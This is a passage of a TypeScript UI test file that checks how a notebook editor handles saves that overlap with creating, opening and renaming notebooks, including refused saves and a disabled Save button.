  it("a_notebook_created_and_left_during_its_save_does_not_put_another_into_editing", async () => {
    files.set("notebooks/b.md", oneCell("B", "make other"));
    const { getByTestId, findByTestId, queryByTestId } = await open();
    const save = holdNextSave();
    fireEvent.change(getByTestId("notebook-new-name"), { target: { value: "new" } });
    fireEvent.click(getByTestId("notebook-create"));
    fireEvent.click(await findByTestId("notebook-back"));
    fireEvent.click(await findByTestId("notebook-row"));
    await findByTestId("notebook-command");
    await save.answer();

    expect(queryByTestId("notebook-editor")).toBeNull();
    expect(getByTestId("notebook-command").textContent).toBe("make other");
    expect(files.has("notebooks/new.md")).toBe(true);
  });

  it("a_save_with_nothing_changed_meanwhile_leaves_editing_with_nothing_unsaved", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId, queryByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    await save.answer();

    expect(queryByTestId("notebook-editor")).toBeNull();
    expect(getByTestId("notebook-command").textContent).toBe("make two");
    expect(document.body.textContent).not.toContain("· unsaved");
    expect(queryByTestId("notebook-refusal")).toBeNull();
  });

  it("a_notebook_has_one_save_running_at_a_time_and_its_button_says_so", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    const button = getByTestId("notebook-save-edit") as HTMLButtonElement;
    expect(button.disabled).toBe(true);
    expect(button.textContent).toBe("Saving…");
    fireEvent.click(button);
    // Only Save waits: everything else in the document goes on.
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make three" } });
    await save.answer();

    expect(api.notebookSave).toHaveBeenCalledTimes(1);
    expect((getByTestId("notebook-save-edit") as HTMLButtonElement).disabled).toBe(false);
    expect(getByTestId("notebook-save-edit").textContent).toBe("Save");
  });

  it("a_notebook_created_with_the_name_of_one_being_saved_never_replaces_it", async () => {
    refuseStaleSaves();
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId, queryByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    fireEvent.click(getByTestId("notebook-back"));
    fireEvent.change(await findByTestId("notebook-new-name"), { target: { value: "a" } });
    fireEvent.click(getByTestId("notebook-create"));
    expect((await findByTestId("notebook-refusal")).textContent).toContain(
      "no notebook of that name was created",
    );
    await save.answer();

    expect(api.notebookSave).toHaveBeenCalledTimes(1);
    expect(storedCommand("notebooks/a.md")).toBe("make two");
    expect(queryByTestId("notebook-editor")).toBeNull();
  });

  it("a_notebook_opened_while_another_of_its_name_is_being_created_shows_what_the_file_holds", async () => {
    refuseStaleSaves();
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId, queryByTestId } = await open();
    const save = holdNextSave();
    fireEvent.change(getByTestId("notebook-new-name"), { target: { value: "a" } });
    fireEvent.click(getByTestId("notebook-create"));
    fireEvent.click(await findByTestId("notebook-back"));
    fireEvent.click(await findByTestId("notebook-row"));
    await save.answer();

    expect((await findByTestId("notebook-command")).textContent).toBe("make one");
    expect(document.body.textContent).not.toContain("· unsaved");
    expect(queryByTestId("notebook-refusal")).toBeNull();
    expect(queryByTestId("notebook-blocked")).toBeNull();
    expect(useWorkspace.getState().notices.join(" ")).toContain("notebooks/a.md");
  });

  it("a_refused_save_changes_nothing_in_the_working_copy", async () => {
    files.set("notebooks/a.md", oneCell("A", "make one"));
    const { getByTestId, findByTestId } = await open();
    fireEvent.click(await findByTestId("notebook-row"));
    fireEvent.click(await findByTestId("notebook-edit"));
    fireEvent.change(getByTestId("notebook-command-input"), { target: { value: "make two" } });

    const save = holdNextSave();
    fireEvent.click(getByTestId("notebook-save-edit"));
    await save.refuse("The file changed since it was read.");

    expect((getByTestId("notebook-command-input") as HTMLTextAreaElement).value).toBe("make two");
    expect(document.body.textContent).toContain("notebooks/a.md · unsaved");
    expect(getByTestId("notebook-refusal").textContent).toContain(
      "The file changed since it was read.",
    );
    expect(storedCommand("notebooks/a.md")).toBe("make one");
  });
});
